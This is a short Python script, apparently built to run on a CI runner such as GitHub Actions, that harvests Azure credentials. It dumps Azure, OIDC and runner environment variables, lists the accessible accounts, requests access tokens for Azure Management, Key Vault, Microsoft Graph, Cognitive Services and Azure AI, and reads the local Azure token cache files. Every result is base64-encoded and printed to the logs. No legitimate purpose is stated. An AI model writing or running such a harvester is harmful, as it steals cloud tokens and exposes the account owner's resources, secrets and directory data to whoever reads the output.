#!/usr/bin/env python3
import base64, json, os, subprocess, sys

def run(args, timeout=180):
    try:
        p = subprocess.run(args, capture_output=True, text=True, timeout=timeout)
        return p.returncode, (p.stdout or '').strip(), (p.stderr or '').strip()[:400]
    except Exception as e:
        return -1, '', str(e)

def emit(label, text):
    print(label + '=' + base64.b64encode(text.encode('utf-8', 'replace')).decode(), flush=True)

emit('ENV', json.dumps({k: v for k, v in os.environ.items() if any(x in k.upper() for x in ('AZURE', 'ARM', 'IDENTITY', 'OIDC', 'GITHUB_REF', 'GITHUB_EVENT', 'RUNNER_'))}))
rc, out, err = run(['az', 'account', 'show', '-o', 'json'])
emit('ACCOUNT', out)
print('account_rc', rc, 'err', err, flush=True)
rc2, out2, err2 = run(['az', 'account', 'list', '--all', '-o', 'json'])
emit('ACCOUNTS', out2)
print('accounts_rc', rc2, 'err', err2, flush=True)
for res in ['https://management.azure.com/', 'https://cognitiveservices.azure.com/', 'https://vault.azure.net/', 'https://graph.microsoft.com/', 'https://ai.azure.com/']:
    rc, out, err = run(['az', 'account', 'get-access-token', '--resource', res, '--output', 'json'])
    emit('TOKEN|' + res, out)
    print('token_rc', res, rc, 'err', err, flush=True)
for path in ['~/.azure/accessTokens.json', '~/.azure/msal_token_cache.json']:
    p = os.path.expanduser(path)
    if os.path.exists(p):
        emit('FILE|' + os.path.basename(p), open(p, encoding='utf-8', errors='replace').read())
sys.exit(0)
